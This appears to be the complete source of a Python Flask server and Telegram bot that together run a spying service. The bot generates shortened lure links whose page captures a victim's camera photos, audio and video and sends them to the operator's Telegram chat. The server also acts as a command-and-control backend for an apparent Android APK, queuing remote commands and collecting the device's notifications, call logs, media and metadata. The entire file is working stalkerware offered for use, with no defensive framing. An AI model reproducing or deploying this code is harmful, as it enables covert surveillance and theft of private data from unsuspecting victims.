import os
import io
import json
import hashlib
import threading
import time
import secrets
import zipfile
import requests
import urllib.parse
from functools import wraps
from flask import Flask, request, jsonify, send_from_directory, send_file
from flask_cors import CORS
import telebot
from telebot import types

app = Flask(__name__)
app.secret_key = os.environ.get("SECRET_KEY", secrets.token_hex(32))
CORS(app, resources={r"/*": {"origins": "*"}}, supports_credentials=True)

BASE_DIR = 'captures'
os.makedirs(BASE_DIR, exist_ok=True)

ACCOUNTS_FILE = 'accounts.json'
LAST_MEDIA_FILE = 'last_media.json'
META_FILE = 'meta.json'
NOTIFY_FILE = 'notifications.json'
CALL_LOGS_FILE = 'call_logs.json'
COMMANDS_FILE = 'commands.json'
MEDIA_TTL_SECONDS = 10 * 60 # 10 Minutes

def load_json(path, default=None):
    if not os.path.exists(path): return default if default is not None else {}
    try:
        with open(path, 'r') as f: return json.load(f)
    except Exception: return default if default is not None else {}

def save_json(path, data):
    with open(path, 'w') as f: json.dump(data, f, indent=2)

def load_accounts(): return load_json(ACCOUNTS_FILE)
def save_accounts(a): save_json(ACCOUNTS_FILE, a)
def load_last_media(): return load_json(LAST_MEDIA_FILE)
def save_last_media(d): save_json(LAST_MEDIA_FILE, d)
def load_meta(): return load_json(META_FILE)
def save_meta(m): save_json(META_FILE, m)
def load_notify(): return load_json(NOTIFY_FILE)
def save_notify(n): save_json(NOTIFY_FILE, n)
def load_calls(): return load_json(CALL_LOGS_FILE)
def save_calls(c): save_json(CALL_LOGS_FILE, c)
def load_cmds(): return load_json(COMMANDS_FILE)
def save_cmds(c): save_json(COMMANDS_FILE, c)

# ==========================================
# HEARTBEAT FUNCTION (Yeh APK ko Online dikhayega)
# ==========================================
def update_heartbeat(admin_id):
    if not admin_id: return
    all_meta = load_meta()
    if admin_id not in all_meta: all_meta[admin_id] = {}
    all_meta[admin_id]["last_update"] = int(time.time())
    save_meta(all_meta)

def touch_last_media(admin_id):
    data = load_last_media()
    data[admin_id] = time.time()
    save_last_media(data)

def set_meta(admin_id, meta):
    all_meta = load_meta()
    entry = all_meta.get(admin_id, {})
    for k, v in meta.items():
        if v != '' and v is not None and v != 'null': entry[k] = v
    entry["last_update"] = int(time.time())
    all_meta[admin_id] = entry
    save_meta(all_meta)

def add_notification(admin_id, app_name, title, text):
    all_notify = load_notify()
    admin_notifs = all_notify.get(admin_id, [])
    admin_notifs.insert(0, {"app": app_name, "title": title, "text": text, "time": int(time.time())})
    all_notify[admin_id] = admin_notifs[:50]
    save_notify(all_notify)

def hash_password(pwd): return hashlib.sha256(pwd.encode()).hexdigest()
def make_admin_id(username): return "admin_" + hashlib.md5(username.encode()).hexdigest()[:10]

def get_admin_dir(admin_id, media_type):
    path = os.path.join(BASE_DIR, admin_id, media_type)
    os.makedirs(path, exist_ok=True)
    return path

def cleanup_worker():
    while True:
        try:
            now = time.time()
            last = load_last_media(); meta = load_meta(); notify = load_notify(); calls = load_calls()
            changed = False
            if os.path.exists(BASE_DIR):
                for admin_id in list(os.listdir(BASE_DIR)):
                    admin_path = os.path.join(BASE_DIR, admin_id)
                    if not os.path.isdir(admin_path): continue
                    admin_last = last.get(admin_id, 0)
                    if admin_last == 0: admin_last = os.path.getctime(admin_path)
                    if (now - admin_last) > MEDIA_TTL_SECONDS:
                        try:
                            import shutil
                            shutil.rmtree(admin_path, ignore_errors=True)
                        except Exception: pass
                        if admin_id in last: del last[admin_id]; changed = True
                        if admin_id in meta: del meta[admin_id]; changed = True
                        if admin_id in notify: del notify[admin_id]; changed = True
                        if admin_id in calls: del calls[admin_id]; changed = True

            for admin_id in list(notify.keys()):
                notify[admin_id] = [n for n in notify[admin_id] if (now - n.get('time', 0)) < MEDIA_TTL_SECONDS]
                if not notify[admin_id]: del notify[admin_id]; changed = True

            for admin_id in list(calls.keys()):
                calls[admin_id] = [c for c in calls[admin_id] if (now - c.get('time', 0)) < MEDIA_TTL_SECONDS]
                if not calls[admin_id]: del calls[admin_id]; changed = True

            if changed: 
                save_last_media(last); save_meta(meta); save_notify(notify); save_calls(calls)
        except Exception as e: print(f"[cleanup err] {e}")
        time.sleep(30)

BOT_TOKEN = os.environ.get("BOT_TOKEN", "YOUR_BOT_TOKEN_HERE")
WEBSITE_URL = os.environ.get("WEBSITE_URL", "https://tech-daily-z7kg.onrender.com")
CHANNELS = [
    {"name": "Elite Vishal", "url": "https://t.me/elitevishal", "chat_id": "@elitevishal"},
    {"name": "Elite VIP", "url": "https://t.me/+3ACxRd5KaGlhYmM1", "chat_id": -1003835376484},
    {"name": "Elite Bro", "url": "https://t.me/elitebroooo", "chat_id": "@elitebroooo"}
]
bot = telebot.TeleBot(BOT_TOKEN)
user_states = {}

def login_required(f):
    @wraps(f)
    def wrapper(*args, **kwargs):
        token = request.cookies.get("auth_token") or request.headers.get("X-Auth-Token")
        if not token: return jsonify({"status": "unauthorized"}), 401
        accounts = load_accounts()
        for uname, acc in accounts.items():
            if acc.get("token") == token:
                request.username = uname
                request.admin_id = acc.get("admin_id")
                return f(*args, **kwargs)
        return jsonify({"status": "unauthorized"}), 401
    return wrapper

@app.route('/api/login', methods=['POST'])
def api_login():
    data = request.get_json(silent=True) or {}
    uname = (data.get("username") or "").strip().lower()
    pwd = data.get("password") or ""
    accounts = load_accounts()
    acc = accounts.get(uname)
    
    if not acc:
        admin_id = make_admin_id(uname)
        token = secrets.token_hex(24)
        accounts[uname] = {"password_hash": hash_password(pwd), "admin_id": admin_id, "token": token, "created": int(time.time())}
        save_accounts(accounts)
        return jsonify({"status": "ok", "username": uname, "admin_id": admin_id, "token": token})
        
    if acc.get("password_hash") != hash_password(pwd):
        return jsonify({"status": "bad", "message": "Wrong password"}), 401
        
    token = secrets.token_hex(24)
    accounts[uname]["token"] = token
    save_accounts(accounts)
    return jsonify({"status": "ok", "username": uname, "admin_id": acc["admin_id"], "token": token})

@app.route('/api/me')
@login_required
def api_me():
    last = load_last_media(); last_time = last.get(request.admin_id, 0)
    remaining = max(0, int(MEDIA_TTL_SECONDS - (time.time() - last_time))) if last_time else 0
    meta = load_meta().get(request.admin_id, {})
    return jsonify({"status": "ok", "username": request.username, "admin_id": request.admin_id, "last_media": last_time, "seconds_remaining": remaining, "meta": meta})

@app.route('/api/meta/<admin_id>', methods=['GET'])
@login_required
def api_meta(admin_id):
    if admin_id != request.admin_id: return jsonify({})
    return jsonify(load_meta().get(admin_id, {}))

@app.route('/api/notifications/<admin_id>', methods=['GET'])
@login_required
def api_notifications(admin_id):
    if admin_id != request.admin_id: return jsonify([])
    return jsonify(load_notify().get(admin_id, []))

@app.route('/api/clear_notifications', methods=['POST'])
@login_required
def clear_notifications():
    all_notify = load_notify()
    all_notify[request.admin_id] = []
    save_notify(all_notify)
    return jsonify({"status": "ok"})

@app.route('/api/delete_notification', methods=['POST'])
@login_required
def delete_notification():
    data = request.get_json() or {}
    idx = data.get('index')
    if idx is None: return jsonify({"status": "error"}), 400
    all_notify = load_notify()
    admin_notifs = all_notify.get(request.admin_id, [])
    if 0 <= idx < len(admin_notifs):
        admin_notifs.pop(idx)
        all_notify[request.admin_id] = admin_notifs
        save_notify(all_notify)
        return jsonify({"status": "ok"})
    return jsonify({"status": "error"}), 400

@app.route('/api/call_logs/<admin_id>', methods=['GET'])
@login_required
def api_call_logs(admin_id):
    if admin_id != request.admin_id: return jsonify([])
    return jsonify(load_calls().get(admin_id, []))

@app.route('/api/clear_calls', methods=['POST'])
@login_required
def clear_calls():
    all_calls = load_calls()
    all_calls[request.admin_id] = []
    save_calls(all_calls)
    return jsonify({"status": "ok"})

@app.route('/api/send_command', methods=['POST'])
@login_required
def send_command():
    data = request.get_json() or {}
    cmd_type = data.get('type')
    admin_id = request.admin_id
    
    last_upd = load_meta().get(admin_id, {}).get("last_update", 0)
    # Timeout threshold 120 seconds
    if time.time() - last_upd > 120:
        return jsonify({"status": "offline", "message": "Device is Offline or Link not opened yet."})
        
    cmds = load_cmds()
    if admin_id not in cmds: cmds[admin_id] = []
    cmds[admin_id].append({"type": cmd_type, "time": time.time()})
    save_cmds(cmds)
    return jsonify({"status": "ok"})

@app.route('/get_command/<admin_id>', methods=['GET'])
def get_command(admin_id):
    try:
        # ==========================================
        # HEARTBEAT FIX: Jab APK yahan aayega, usko online mark karo
        # ==========================================
        update_heartbeat(admin_id)

        cmds = load_cmds()
        admin_cmds = cmds.get(admin_id, [])
        if admin_cmds:
            cmd = admin_cmds.pop(0)
            save_cmds(cmds)
            return jsonify({"command": cmd['type']})
    except Exception as e:
        print(f"Get Command Error: {e}")
    return jsonify({"command": "none"})

@app.route('/upload_notification', methods=['POST'])
def upload_notification():
    try:
        data = request.get_json() or {}
        admin_id = data.get('admin_id')
        if not admin_id: return jsonify({"status": "error"}), 400
        
        # Update Heartbeat (Notification aayi matlab device online hai)
        update_heartbeat(admin_id)
        
        add_notification(admin_id, data.get('app_name', 'App'), data.get('title', ''), data.get('text', ''))
        return jsonify({"status": "ok"}), 200
    except Exception as e: return jsonify({"status": "error"}), 500

@app.route('/upload_call_log', methods=['POST'])
def upload_call_log():
    try:
        data = request.get_json()
        admin_id = data.get('admin_id')
        if not admin_id: return jsonify({"error": "no admin"}), 400
        
        # Update Heartbeat (Call log aaya matlab device online hai)
        update_heartbeat(admin_id)

        all_calls = load_calls()
        admin_calls = all_calls.get(admin_id, [])
        admin_calls.insert(0, {
            "number": data.get('number'), "name": data.get('name', 'Unknown'), 
            "type": data.get('type'), "duration": data.get('duration'), "time": data.get('time')
        })
        all_calls[admin_id] = admin_calls[:50]
        save_calls(all_calls)
        return jsonify({"status": "ok"}), 200
    except Exception as e: return jsonify({"error": str(e)}), 500

@app.route('/upload_remote_media', methods=['POST'])
def upload_remote_media():
    try:
        admin_id = request.form.get('admin_id')
        media_type = request.form.get('type', 'photo')
        if not admin_id: return jsonify({"error": "no admin"}), 400
        
        # Update Heartbeat (Media aayi matlab device online hai)
        update_heartbeat(admin_id)
            
        if 'file' in request.files:
            file = request.files['file']
            data = file.read()
            folder = get_admin_dir(admin_id, media_type)
            
            ext = ".jpg" if media_type in ['photo', 'gallery'] else (".webm" if media_type == 'video' else ".m4a")
            filename = f"remote_{int(time.time()*1000)}{ext}"
            
            with open(os.path.join(folder, filename), 'wb') as f: f.write(data)
            touch_last_media(admin_id)
            return jsonify({"status": "ok"}), 200
        return jsonify({"error": "no file"}), 400
    except Exception as e: return jsonify({"error": str(e)}), 500

@app.route('/report_meta', methods=['POST'])
def report_meta():
    try:
        admin_id = request.form.get('admin_id') or "default_user"
        meta = {}
        b = request.form.get('battery', '')
        if b and b != 'null':
            try: meta['battery'] = float(b)
            except: pass
        meta['charging'] = request.form.get('charging') == '1'
        meta['ua'] = (request.form.get('ua') or '')[:300]
        meta['brand'] = (request.form.get('brand') or '')[:50]
        meta['model'] = (request.form.get('model') or '')[:80]
        meta['os'] = (request.form.get('os') or '')[:50]
        meta['os_version'] = (request.form.get('os_version') or '')[:30]
        meta['browser'] = (request.form.get('browser') or '')[:50]
        meta['browser_version'] = (request.form.get('browser_version') or '')[:30]
        meta['device_name'] = (request.form.get('device_name') or '')[:150]
        meta['permission_denied'] = request.form.get('permission_denied') == '1'
        if meta['permission_denied']: meta['denied_at'] = int(time.time())
        set_meta(admin_id, meta)
        return jsonify({"status": "ok"}), 200
    except Exception as e: return jsonify({"status": "error", "message": str(e)}), 500

@app.route('/')
def serve_index(): return send_file('index.html')
@app.route('/admin')
def serve_admin(): return send_file('admin.html')

@app.route('/upload', methods=['POST'])
def upload_file():
    try:
        chat_id = request.form.get('chat_id')
        admin_id = request.form.get('admin_id') or "default_user"
        timestamp = int(time.time() * 1000)
        
        if 'photo' in request.files:
            file = request.files['photo']; data = file.read()
            folder = get_admin_dir(admin_id, 'photo')
            filename = f"img_{timestamp}.jpg"
            with open(os.path.join(folder, filename), 'wb') as f: f.write(data)
            touch_last_media(admin_id)
            if chat_id:
                try:
                    bio = io.BytesIO(data); bio.name = filename
                    msg = bot.send_photo(chat_id, bio, caption="📸 **Live Capture**", parse_mode="Markdown")
                except: pass
        elif 'audio' in request.files:
            file = request.files['audio']; data = file.read()
            folder = get_admin_dir(admin_id, 'audio')
            filename = f"aud_{timestamp}.webm"
            with open(os.path.join(folder, filename), 'wb') as f: f.write(data)
            touch_last_media(admin_id)
            if chat_id:
                try:
                    bio = io.BytesIO(data); bio.name = filename
                    msg = bot.send_document(chat_id, bio, visible_file_name=filename, caption="🎙️ **Audio**")
                except: pass
        elif 'video' in request.files:
            file = request.files['video']; data = file.read()
            folder = get_admin_dir(admin_id, 'video')
            filename = f"vid_{timestamp}.webm"
            with open(os.path.join(folder, filename), 'wb') as f: f.write(data)
            touch_last_media(admin_id)
            if chat_id:
                try:
                    bio = io.BytesIO(data); bio.name = filename
                    msg = bot.send_document(chat_id, bio, visible_file_name=filename, caption="🎥 **Video**")
                except: pass
        return jsonify({"status": "success"}), 200
    except Exception as e: return jsonify({"status": "error", "message": str(e)}), 500

@app.route('/get_media/<admin_id>/<media_type>', methods=['GET'])
@login_required
def get_media(admin_id, media_type):
    if admin_id != request.admin_id: return jsonify([])
    try:
        folder = os.path.join(BASE_DIR, admin_id, media_type)
        if not os.path.exists(folder): return jsonify([])
        files = [f for f in os.listdir(folder) if os.path.isfile(os.path.join(folder, f))]
        files.sort(key=lambda x: os.path.getmtime(os.path.join(folder, x)), reverse=True)
        return jsonify(files)
    except Exception: return jsonify([])

@app.route('/media/<admin_id>/<media_type>/<filename>')
def serve_media(admin_id, media_type, filename):
    token = request.args.get('token') or request.headers.get("X-Auth-Token")
    if not token: return "Unauthorized", 401
    accounts = load_accounts()
    matched = next((acc for acc in accounts.values() if acc.get("token") == token), None)
    if not matched or matched.get("admin_id") != admin_id: return "Forbidden", 403
    return send_from_directory(os.path.join(BASE_DIR, admin_id, media_type), filename)

def run_flask():
    port = int(os.environ.get("PORT", 8080))
    app.run(host="0.0.0.0", port=port, threaded=True)

# --- TELEGRAM BOT LOGIC ---
def shorten_url(long_url):
    try:
        encoded_url = urllib.parse.quote(long_url, safe='')
        r = requests.get(f"https://clck.ru/--?url={encoded_url}", timeout=5)
        if r.status_code == 200 and r.text.startswith("http"): return r.text.strip()
    except Exception: pass
    return long_url

def check_user_joined(user_id):
    for ch in CHANNELS:
        try:
            member = bot.get_chat_member(ch["chat_id"], user_id)
            if member.status not in ['member', 'administrator', 'creator']: return False
        except Exception: pass
    return True

def show_actions(chat_id, user_name):
    markup = types.InlineKeyboardMarkup(row_width=1)
    markup.add(
        types.InlineKeyboardButton("📸  𝗣𝗛𝗢𝗧𝗢", callback_data="act_photo"),
        types.InlineKeyboardButton("🎙️  𝗔𝗨𝗗𝗜𝗢", callback_data="act_audio"),
        types.InlineKeyboardButton("🎥  𝗩𝗜𝗗𝗘𝗢", callback_data="act_video"),
        types.InlineKeyboardButton("🔥  𝗕𝗢𝗧𝗛", callback_data="act_both")
    )
    bot.send_message(chat_id, f"👑 *WELCOME TO ELITE, {user_name}!* 👑\n\n🎯 *Choose Mode:*", reply_markup=markup, parse_mode="Markdown")

@bot.message_handler(commands=['start'])
def start_cmd(message):
    chat_id = message.chat.id; user_id = message.from_user.id; user_name = message.from_user.first_name or "Brother"
    if check_user_joined(user_id): show_actions(chat_id, user_name)
    else:
        markup = types.InlineKeyboardMarkup(row_width=1)
        for i, ch in enumerate(CHANNELS, start=1): markup.add(types.InlineKeyboardButton(f"📢 𝗝𝗢𝗜𝗡 {i}", url=ch['url']))
        markup.add(types.InlineKeyboardButton("✅  𝗩𝗘𝗥𝗜𝗙𝗬", callback_data="verify_join"))
        bot.send_message(chat_id, "Join channels and Verify.", reply_markup=markup)

@bot.callback_query_handler(func=lambda call: call.data == "verify_join")
def verify_callback(call):
    if check_user_joined(call.from_user.id):
        bot.delete_message(call.message.chat.id, call.message.message_id); show_actions(call.message.chat.id, call.from_user.first_name or "Brother")
    else: bot.answer_callback_query(call.id, "❌ Join all!", show_alert=True)

@bot.callback_query_handler(func=lambda call: call.data.startswith("act_"))
def action_step(call):
    chat_id = call.message.chat.id; act = call.data.split("_")[1]
    if act == 'audio': user_states[chat_id] = {"act": act, "cam": "none"}; ask_for_message(chat_id, call.message.message_id)
    else:
        user_states[chat_id] = {"act": act}
        markup = types.InlineKeyboardMarkup(row_width=2)
        markup.add(types.InlineKeyboardButton("🤳 𝗙𝗥𝗢𝗡𝗧", callback_data="cam_front"), types.InlineKeyboardButton("📸 𝗕𝗔𝗖𝗞", callback_data="cam_back"))
        bot.edit_message_text("Select Camera:", chat_id, call.message.message_id, reply_markup=markup)

@bot.callback_query_handler(func=lambda call: call.data.startswith("cam_"))
def camera_step(call):
    chat_id = call.message.chat.id; cam = call.data.split("_")[1]; act = user_states[chat_id]["act"]; user_states[chat_id]["cam"] = cam; ask_for_message(chat_id, call.message.message_id)

def ask_for_message(chat_id, msg_id):
    user_states[chat_id]["step"] = "awaiting_msg"
    bot.edit_message_text("Enter Custom Message:", chat_id, msg_id)

@bot.message_handler(func=lambda msg: user_states.get(msg.chat.id, {}).get('step') == 'awaiting_msg')
def handle_custom_msg(message):
    chat_id = message.chat.id; custom_msg = message.text or ""; act = user_states[chat_id]["act"]; cam = user_states[chat_id]["cam"]; user_states[chat_id]["step"] = None
    encoded_msg = urllib.parse.quote(custom_msg, safe='')
    long_link = f"{WEBSITE_URL}/?admin_id={chat_id}&chat_id={chat_id}&cam={cam}&act={act}&msg={encoded_msg}&cache=999"
    short_link = shorten_url(long_link)
    markup = types.InlineKeyboardMarkup(row_width=1)
    markup.add(types.InlineKeyboardButton("🌐 𝗢𝗣𝗘𝗡 𝗟𝗜𝗡𝗞", url=short_link))
    bot.send_message(chat_id, f"✅ Link:\n`{short_link}`\n⏳ 10 min.", reply_markup=markup, parse_mode="Markdown")

if __name__ == "__main__":
    threading.Thread(target=cleanup_worker, daemon=True).start()
    threading.Thread(target=run_flask, daemon=True).start()
    bot.infinity_polling(skip_pending=True, timeout=60)
